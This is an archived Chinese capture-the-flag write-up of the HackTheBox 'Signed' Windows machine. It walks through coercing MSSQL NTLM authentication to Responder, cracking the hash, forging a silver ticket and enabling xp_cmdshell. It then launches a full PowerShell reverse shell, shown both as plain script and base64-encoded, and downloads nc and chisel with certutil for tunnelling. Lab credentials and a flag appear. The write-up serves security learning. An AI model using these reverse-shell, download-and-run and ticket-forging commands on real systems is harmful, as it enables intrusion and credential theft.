---
title: HTB Signed
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/09/26/htb-signed
published_at: '2026-09-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Signed About Signed is a medium-diff…
license: 版权归原作者所有
content_hash: sha256:265411e2d01ef239641031bf19ba3bdc74ed3a40d3348f2a49adc4988da2408c
---

> **原文标题**：HTB Signed
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/09/26/htb-signed>
> **发布日期**：2026-09-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年9月26日2026年12月11日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB Signed

#### About

`Signed` is a medium-difficulty Windows machine that demonstrates the exploitation of an MSSQL server by extracting the NTLMv2 hash of the service account running the instance and cracking the hash to obtain its password. This enables the issuance of silver tickets for user impersonation and service access. The domain is then enumerated via the MSSQL instance to gather the necessary information to impersonate the Administrator account and grant command execution through the MSSQL service. For privilege escalation, the recently discovered [CVE-2025-33073](https://nvd.nist.gov/vuln/detail/CVE-2025-33073), an NTLM reflection attack, is leveraged to perform self-relaying even with signing enforced, providing access to the `WinRMS` interface.

## 信息收集

端口扫描：

```bash
sudo nmap --min-rate 10000 -p-  10.129.242.173

┌─[eu-dedivip-5]─[10.10.14.159]─[zeeker001fr@htb-xrp15muknt]─[~]
└──╼ [★]$ sudo nmap --min-rate 10000 -p- 10.129.242.173
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-22 09:15 EDT
Nmap scan report for 10.129.242.173
Host is up (0.16s latency).
Not shown: 65534 filtered tcp ports (no-response)
PORT     STATE SERVICE
1433/tcp open  ms-sql-s
```

详细信息扫描：

```bash
┌─[eu-dedivip-5]─[10.10.14.159]─[zeeker001fr@htb-xrp15muknt]─[~]
└──╼ [★]$ sudo nmap -sT -sC -sV -O -Pn -p1433,9001 10.129.242.173
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-22 09:25 EDT
Nmap scan report for 10.129.242.173
Host is up.

PORT     STATE    SERVICE    VERSION
1433/tcp filtered ms-sql-s
9001/tcp filtered tor-orport
Too many fingerprints match this host to give specific OS details

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.70 seconds
```

看看UDP：

```bash
sudo nmap -sU --top-ports 100
```

看看漏洞脚本扫描：

```bash
┌─[eu-dedivip-5]─[10.10.14.159]─[zeeker001fr@htb-xrp15muknt]─[~]
└──╼ [★]$ sudo nmap -sU --top-ports  100 -Pn 10.129.242.173
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-22 09:30 EDT
Nmap scan report for 10.129.242.173
Host is up (1.7s latency).
Not shown: 99 filtered udp ports (host-unreach)
PORT    STATE         SERVICE
177/udp open|filtered xdmcp

Nmap done: 1 IP address (1 host up) scanned in 128.65 seconds
```

XDMCP（X Display Manager Control Protocol）是一种用于远程桌面连接的协议，它允许用户通过网络访问Linux系统的图形用户界面。XDMCP工作在UDP端口177上，通过发送查询包（Query packet）来请求显示管理器（Display Manager）启动会话。如果显示管理器允许该X服务器的访问，它会回应一个愿意包（Willing packet）。

上面的信息收集ms就已经说明这是一台Windows。

那就直接看msmql吧，题目给了关键信息：

#### Machine Information

As is common in real life Windows penetration tests, you will start the Signed box with credentials for the following account which can be used to access the MSSQL service: scott / Sm230#C5NatH

使用不带用户，密码的链接我们得到了操作系统信息：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc mssql 10.129.242.173
MSSQL       10.129.242.173  1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:SIGNED.HTB) (EncryptionReq:False)
```

Windows 10 / Server 2019 Build

让我们链接数据库：

```bash
nxc mssql 10.129.35.207 -u 'scott' -p 'Sm230#C5NatH'
──(kali㉿kali)-[~/Desktop]
└─$ nxc mssql 10.129.242.173 -u 'scott' -p 'Sm230#C5NatH' --local-auth
MSSQL       10.129.242.173  1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:SIGNED.HTB) (EncryptionReq:False)
MSSQL       10.129.242.173  1433   DC01             [+] DC01\scott:Sm230#C5NatH
```

![image-20260923111630199](./images/02.webp)

让我们链接数据库：

```bash
impacket-mssqlclient scott:Sm230#[email protected]
```

![image-20260923112002900](./images/03.webp)

我们是guest，意味着权限很低。

Try to make the SQL server connect to your server via NTLM authentication.

xp_dirtree

它的主要功能是**读取并列出指定路径（本地文件系统或网络共享路径）下的目录结构**

smb服务虽然也可以获得NTLM hash，但是只有在访问资源的时候才会产生记录，我们将使用xp_dirtree来远程访问smb，配合responder抓取NTML

使用responder监听，窃取NTLMv2

```bash
sudo responder -I tun0
```

![image-20260923195833790](./images/04.webp)

![image-20260923200447920](./images/05.webp)

抓取到了hash

```bash
┌──(qingshu㉿localhost)-[~]
└─$ hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 ) - Platform #1 [Intel(R) Corporation]
=============================================================
* Device #01: Intel(R) Graphics [0x46a3], 3556/7113 MB (512 MB allocatable), 8MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 650 MB (6845 MB free)

Dictionary cache built:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507
* Keyspace..: 14344385
* Runtime...: 0 secs

MSSQLSVC::SIGNED:8dc0f43f700da9fd:d293c37ac27a6a2df9f89ba7cd512d7a:010100000000000080ac4ee2954bdd014a8760b13adfb24a0000000002000800360034004a00410001001e00570049004e002d0058003700460048005600490059004800570042004b0004003400570049004e002d0058003700460048005600490059004800570042004b002e00360034004a0041002e004c004f00430041004c0003001400360034004a0041002e004c004f00430041004c0005001400360034004a0041002e004c004f00430041004c000700080080ac4ee2954bdd01060004000200000008003000300000000000000000000000003000007e32c9bd7a362ba3d5561a3704cf74e043ae8f0e6222393d6d90ba2f8bb3c2660a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310037002e00380031000000000000000000:purPLE9795!@

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: MSSQLSVC::SIGNED:8dc0f43f700da9fd:d293c37ac27a6a2df...000000
Time.Started.....: Wed Sep 23 20:29:29 2026 (1 sec)
Time.Estimated...: Wed Sep 23 20:29:30 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  3218.8 kH/s (12.48ms) @ Accel:149 Loops:1 Thr:56 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 4539136/14344385 (31.64%)
Rejected.........: 0/4539136 (0.00%)
Restore.Point....: 4472384/14344385 (31.18%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: pxndrxsx95 -> premiumpack6
Hardware.Mon.#01.: N/A

Started: Wed Sep 23 20:29:19 2026
Stopped: Wed Sep 23 20:29:32 2026
```

SIGNED/purPLE9795!@

dc01

SIGNED/mssqlsvc

What’s the domain SID of the `SINGED.HTB` domain

加上本地windows账户认证进行mssql登录：

```bash
impacket-mssqlclient signed.htb/mssqlsvc:'purPLE9795!@'@10.129.242.173 -windows-auth
```

![image-20260923205315736](./images/06.webp)

可以伪造登录。

mssqlsvc大概就是域账户用户。

接下来伪造白银票据

Kerberos是一种基于加密票据的网络身份认证协议，通过可信第三方（KDC）实现客户端与服务端的安全双向认证,我们的目的就是想办法链接到系统，因此在此思路就是找到拥有执行xp_cmdshell命令的用户。

![image-20260924205328367](./images/07.webp)

因此，只要能拿到白银票据我们就能使用xp_cmdshell命令。

前面爆破的用户名机器用户密码是windwos本地用户，很可能就是域用户。来验证一下：

```bash
nxc mssql 10.129.242.173 -u 'scott' -p 'Sm230#C5NatH' --local-auth --rid-brute 2000

┌──(kali㉿kali)-[~/Desktop]
└─$ nxc mssql 10.129.242.173 -u 'scott' -p 'Sm230#C5NatH' --local-auth --rid-brute 2000
MSSQL       10.129.242.173  1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:SIGNED.HTB) (EncryptionReq:False)
MSSQL       10.129.242.173  1433   DC01             [+] DC01\scott:Sm230#C5NatH
MSSQL       10.129.242.173  1433   DC01             498: SIGNED\Enterprise Read-only Domain Controllers
MSSQL       10.129.242.173  1433   DC01             500: SIGNED\Administrator
MSSQL       10.129.242.173  1433   DC01             501: SIGNED\Guest
MSSQL       10.129.242.173  1433   DC01             502: SIGNED\krbtgt
MSSQL       10.129.242.173  1433   DC01             512: SIGNED\Domain Admins
MSSQL       10.129.242.173  1433   DC01             513: SIGNED\Domain Users
MSSQL       10.129.242.173  1433   DC01             514: SIGNED\Domain Guests
MSSQL       10.129.242.173  1433   DC01             515: SIGNED\Domain Computers
MSSQL       10.129.242.173  1433   DC01             516: SIGNED\Domain Controllers
MSSQL       10.129.242.173  1433   DC01             517: SIGNED\Cert Publishers
MSSQL       10.129.242.173  1433   DC01             518: SIGNED\Schema Admins
MSSQL       10.129.242.173  1433   DC01             519: SIGNED\Enterprise Admins
MSSQL       10.129.242.173  1433   DC01             520: SIGNED\Group Policy Creator Owners
MSSQL       10.129.242.173  1433   DC01             521: SIGNED\Read-only Domain Controllers
MSSQL       10.129.242.173  1433   DC01             522: SIGNED\Cloneable Domain Controllers
MSSQL       10.129.242.173  1433   DC01             525: SIGNED\Protected Users
MSSQL       10.129.242.173  1433   DC01             526: SIGNED\Key Admins
MSSQL       10.129.242.173  1433   DC01             527: SIGNED\Enterprise Key Admins
MSSQL       10.129.242.173  1433   DC01             553: SIGNED\RAS and IAS Servers
MSSQL       10.129.242.173  1433   DC01             571: SIGNED\Allowed RODC Password Replication Group
MSSQL       10.129.242.173  1433   DC01             572: SIGNED\Denied RODC Password Replication Group
MSSQL       10.129.242.173  1433   DC01             1000: SIGNED\DC01$
MSSQL       10.129.242.173  1433   DC01             1101: SIGNED\DnsAdmins
MSSQL       10.129.242.173  1433   DC01             1102: SIGNED\DnsUpdateProxy
MSSQL       10.129.242.173  1433   DC01             1103: SIGNED\mssqlsvc
MSSQL       10.129.242.173  1433   DC01             1104: SIGNED\HR
MSSQL       10.129.242.173  1433   DC01             1105: SIGNED\IT
MSSQL       10.129.242.173  1433   DC01             1106: SIGNED\Finance
MSSQL       10.129.242.173  1433   DC01             1107: SIGNED\Developers
MSSQL       10.129.242.173  1433   DC01             1108: SIGNED\Support
MSSQL       10.129.242.173  1433   DC01             1109: SIGNED\oliver.mills
MSSQL       10.129.242.173  1433   DC01             1110: SIGNED\emma.clark
MSSQL       10.129.242.173  1433   DC01             1111: SIGNED\liam.wright
MSSQL       10.129.242.173  1433   DC01             1112: SIGNED\noah.adams
MSSQL       10.129.242.173  1433   DC01             1113: SIGNED\ava.morris
MSSQL       10.129.242.173  1433   DC01             1114: SIGNED\sophia.turner
MSSQL       10.129.242.173  1433   DC01             1115: SIGNED\james.morgan
MSSQL       10.129.242.173  1433   DC01             1116: SIGNED\mia.cooper
MSSQL       10.129.242.173  1433   DC01             1117: SIGNED\elijah.brooks
MSSQL       10.129.242.173  1433   DC01             1118: SIGNED\isabella.evans
MSSQL       10.129.242.173  1433   DC01             1119: SIGNED\lucas.murphy
MSSQL       10.129.242.173  1433   DC01             1120: SIGNED\william.johnson
MSSQL       10.129.242.173  1433   DC01             1121: SIGNED\charlotte.price
MSSQL       10.129.242.173  1433   DC01             1122: SIGNED\henry.bennett
MSSQL       10.129.242.173  1433   DC01             1123: SIGNED\amelia.kelly
MSSQL       10.129.242.173  1433   DC01             1124: SIGNED\jackson.gray
MSSQL       10.129.242.173  1433   DC01             1125: SIGNED\harper.diaz
MSSQL       10.129.242.173  1433   DC01             1126: SIGNED\SQLServer2005SQLBrowserUser$DC01
```

MSSQL 10.129.242.173 1433 DC01 1103: SIGNED\mssqlsvc

的确如此。

```bash
impacket-ticketer -nthash <机器账户的NT_Hash> -domain-sid <域SID> -domain signed.htb -spn mssql/dc01.signed.htb
```

编码mssqlsvc用户的口令NTML值，即ntlmhash：

```bash
python3 -c 'from impacket.ntlm import compute_nthash; print(compute_nthash("purPLE9795!@").hex())'
└─$ python3 -c 'from impacket.ntlm import compute_nthash; print(compute_nthash("purPLE9795!@").hex())'
ef699384c3285c54128a3ee1ddb1a0cc
```

```bash
echo -n 'purPLE9795!@' | iconv -f UTF-8 -t UTF-16LE | openssl dgst -md4

┌──(kali㉿kali)-[~/Desktop]
└─$ echo -n 'purPLE9795!@' | iconv -f UTF-8 -t UTF-16LE | openssl dgst -md4

MD4(stdin)= ef699384c3285c54128a3ee1ddb1a0cc
```

查看具有 sysadmin 服务器角色的所有成员。

```bash
EXEC sp_helpsrvrolemember 'sysadmin';
```

![image-20260924210809162](./images/08.webp)

```bash
SQL (SIGNED\mssqlsvc  guest@master)> EXEC sp_helpsrvrolemember 'sysadmin';
ServerRole   MemberName                                                                            MemberSID
----------   -------------------------   -------------------------------------------------------------------
sysadmin     sa                                                                                        b'01'
sysadmin     SIGNED\IT                           b'0105000000000005150000005b7bb0f398aa2245ad4a1ca451040000'
sysadmin     NT SERVICE\SQLWriter        b'010600000000000550000000732b9753646ef90356745cb675c3aa6cd6b4d28b'
sysadmin     NT SERVICE\Winmgmt          b'0106000000000005500000005a048ddff9c7430ab450d4e7477a2172ab4170f4'
sysadmin     NT SERVICE\MSSQLSERVER      b'010600000000000550000000e20f4fe7b15874e48e19026478c2dc9ac307b83e'
sysadmin     NT SERVICE\SQLSERVERAGENT   b'010600000000000550000000dca88f14b79fd47a992a3d8943f829a726066357'
```

sysadmin SIGNED\IT 这个组是sysadmin用户，是域里面的用户组。可以作为我们的利用对象，其对应SID:

```bash
S-1-5-21-4088429403-1159899800-2753317549-1105
```

`$Recycle.Bin` 文件夹下为**每一个在此计算机上使用过回收站的用户**创建了一个以其 **SID** 命名的专属文件夹，直接dirtree这个文件也能得到SID.

我们得到了ntmlhash,SID,

```bash
impacket-ticketer -nthash ef699384c3285c54128a3ee1ddb1a0cc -domain signed.htb -domain-sid S-1-5-21-4088429403-1159899800-2753317549 -spn MSSQLSvc/dc01.signed.htb -groups 1105 -user-id 500 Administrator
```

注入票据到环境变量：

```bas
export KRB5CCNAME=Administrator.ccache
```

利用票据登录：

```bash
impacket-mssql dc01.signed.htb -k
```

```bash
SQL (SIGNED\Administrator  dbo@master)> enable_xp_cmdshell
INFO(DC01): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(DC01): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (SIGNED\Administrator  dbo@master)> xp_cmdshell whoami
output
---------------
signed\mssqlsvc
NULL
```

Powershell反弹tcpshell连接：

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.17.81", 9001);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535 | % { 0 };

while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i);
    $sendback = (iex $data 2>&1 | Out-String);
    $sendback2 = $sendback + "PS " + (pwd).Path + "> ";
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte, 0, $sendbyte.Length);
    $stream.Flush()
};
$client.Close()
```

写入文件之后，需要进行编码转化，powershell支持16LE编码的base64

```bash
iconv -f UTF-8 -t UTF-16LE payload.ps1 | base64 -w 0; echo
```

生成完成 之后会遇到超出128个字符，我们只需要添加`EXEC master..`即可，这是mssql的一个特性：

```bash
EXEC master..xp_cmdshell 'powershell.exe -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA3AC4AOAAxACIALAAgADkAMAAwADEAKQA7AAoAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsACgBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1ACAAfAAgACUAIAB7ACAAMAAgAH0AOwAKAAoAdwBoAGkAbABlACAAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApACAAewAKACAAIAAgACAAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABpACkAOwAKACAAIAAgACAAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwApADsACgAgACAAIAAgACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7AAoAIAAgACAAIAAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7AAoAIAAgACAAIAAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAgADAALAAgACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7AAoAIAAgACAAIAAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQAKAH0AOwAKACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAAoA'
```

![image-20260926102553252](./images/09.webp)

成功连接

让我们查看权限：

```bash
PS C:\Windows\system32> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                        State
============================= ================================== ========
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process Disabled
SeChangeNotifyPrivilege       Bypass traverse checking           Enabled
SeCreateGlobalPrivilege       Create global objects              Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set     Disabled
PS C:\Windows\system32>
```

不管怎么说，还是先保持下载nc，直接通过nc连接,尝试之后nc程序阻塞。

在桌面找到user.txt。

```bash
0e6faccb70f82f52cfe416c2ebc5feff
```

## 提权NT

What’s the CVE ID of the vulnerability that was disclosed in 2025, which is about improper access control in Windows SMB, allowing an authorized attacker to elevate privileges over a network?

CVE-2025-33073

在此，尝试了windows的winpeas提权脚本，但是没有回显，这可能是有安全中心之类的软件，这也证明了为什么nc没有连接成功，阻塞。

使用Powershell查看用户的SID:

```bash
S C:\programdata> Get-WmiObject win32_useraccount

AccountType : 512
Caption     : SIGNED\Administrator
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-500
FullName    :
Name        : Administrator

AccountType : 512
Caption     : SIGNED\Guest
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-501
FullName    :
Name        : Guest

AccountType : 512
Caption     : SIGNED\krbtgt
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-502
FullName    :
Name        : krbtgt

AccountType : 512
Caption     : SIGNED\mssqlsvc
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1103
FullName    : mssqlsvc
Name        : mssqlsvc

AccountType : 512
Caption     : SIGNED\oliver.mills
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1109
FullName    :
Name        : oliver.mills

AccountType : 512
Caption     : SIGNED\emma.clark
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1110
FullName    :
Name        : emma.clark

AccountType : 512
Caption     : SIGNED\liam.wright
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1111
FullName    :
Name        : liam.wright

AccountType : 512
Caption     : SIGNED\noah.adams
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1112
FullName    :
Name        : noah.adams

AccountType : 512
Caption     : SIGNED\ava.morris
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1113
FullName    :
Name        : ava.morris

AccountType : 512
Caption     : SIGNED\sophia.turner
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1114
FullName    :
Name        : sophia.turner

AccountType : 512
Caption     : SIGNED\james.morgan
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1115
FullName    :
Name        : james.morgan

AccountType : 512
Caption     : SIGNED\mia.cooper
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1116
FullName    :
Name        : mia.cooper

AccountType : 512
Caption     : SIGNED\elijah.brooks
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1117
FullName    :
Name        : elijah.brooks

AccountType : 512
Caption     : SIGNED\isabella.evans
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1118
FullName    :
Name        : isabella.evans

AccountType : 512
Caption     : SIGNED\lucas.murphy
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1119
FullName    :
Name        : lucas.murphy

AccountType : 512
Caption     : SIGNED\william.johnson
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1120
FullName    :
Name        : william.johnson

AccountType : 512
Caption     : SIGNED\charlotte.price
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1121
FullName    :
Name        : charlotte.price

AccountType : 512
Caption     : SIGNED\henry.bennett
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1122
FullName    :
Name        : henry.bennett

AccountType : 512
Caption     : SIGNED\amelia.kelly
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1123
FullName    :
Name        : amelia.kelly

AccountType : 512
Caption     : SIGNED\jackson.gray
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1124
FullName    :
Name        : jackson.gray

AccountType : 512
Caption     : SIGNED\harper.diaz
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1125
FullName    :
Name        : harper.diaz
```

What port is only allowed to access from within the machine that allows users to authenticate and execute commands over HTTPS?

[mverschu/CVE-2025-33073: PoC Exploit for the NTLM reflection SMB flaw.](https://github.com/mverschu/CVE-2025-33073)

```bash
┌─[eu-free-1]─[10.10.15.12]─[zeeker001fr@htb-azj5j6kudt]─[~]
└──╼ [★]$ iconv -f UTF-8 -t UTF-16LE shell | base64 -w 0; echo
JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA1AC4AMQAyACIALAAgADkAMAAwADEAKQA7AAoAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsACgBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1ACAAfAAgACUAIAB7ACAAMAAgAH0AOwAKAAoAdwBoAGkAbABlACAAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApACAAewAKACAAIAAgACAAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABpACkAOwAKACAAIAAgACAAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwApADsACgAgACAAIAAgACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7AAoAIAAgACAAIAAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7AAoAIAAgACAAIAAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAgADAALAAgACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7AAoAIAAgACAAIAAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQAKAH0AOwAKACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAAoA
```

certutil.exe -urlcache -split -f http://10.10.15.22/nc64.exe c:\programdata\nc64.exe

certutil.exe -urlcache -split -f http://10.10.17.81:9009/nc64.exe c:\programdata\nc64.exe

查看tcp开放情况，发现由winrm的https端口，5986

```bash
PS C:\programdata> netstat -ano -p tcp

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:88             0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       916
  TCP    0.0.0.0:389            0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:464            0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:593            0.0.0.0:0              LISTENING       916
  TCP    0.0.0.0:636            0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       4148
  TCP    0.0.0.0:3268           0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:3269           0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:5986           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:9389           0.0.0.0:0              LISTENING       2556
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       488
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       1228
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1596
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:49673          0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:49674          0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:49675          0.0.0.0:0              LISTENING       3024
  TCP    0.0.0.0:49678          0.0.0.0:0              LISTENING       628
  TCP    0.0.0.0:49682          0.0.0.0:0              LISTENING       648
  TCP    0.0.0.0:50677          0.0.0.0:0              LISTENING       2488
  TCP    0.0.0.0:51178          0.0.0.0:0              LISTENING       2360
  TCP    10.129.144.131:53      0.0.0.0:0              LISTENING       2360
  TCP    10.129.144.131:139     0.0.0.0:0              LISTENING       4
  TCP    10.129.144.131:1433    10.10.15.12:38110      ESTABLISHED     4148
  TCP    10.129.144.131:51166   10.10.15.12:9001       ESTABLISHED     4552
  TCP    10.129.144.131:57573   10.10.15.12:9001       CLOSE_WAIT      4204
  TCP    10.129.144.131:58095   10.10.17.81:9001       ESTABLISHED     1428
  TCP    127.0.0.1:53           0.0.0.0:0              LISTENING       2360
  TCP    127.0.0.1:1434         0.0.0.0:0              LISTENING       4148
```

## 使用chisel进入内网

kali开启Chisel：

```bash
chisel server --reverse -p 8080 -v --socks5
```

windows机器要准备好chisel，使用certutil.exe下载即可：

```bash
.\chisel.exe client 10.10.17.81:8080 R:socks
```

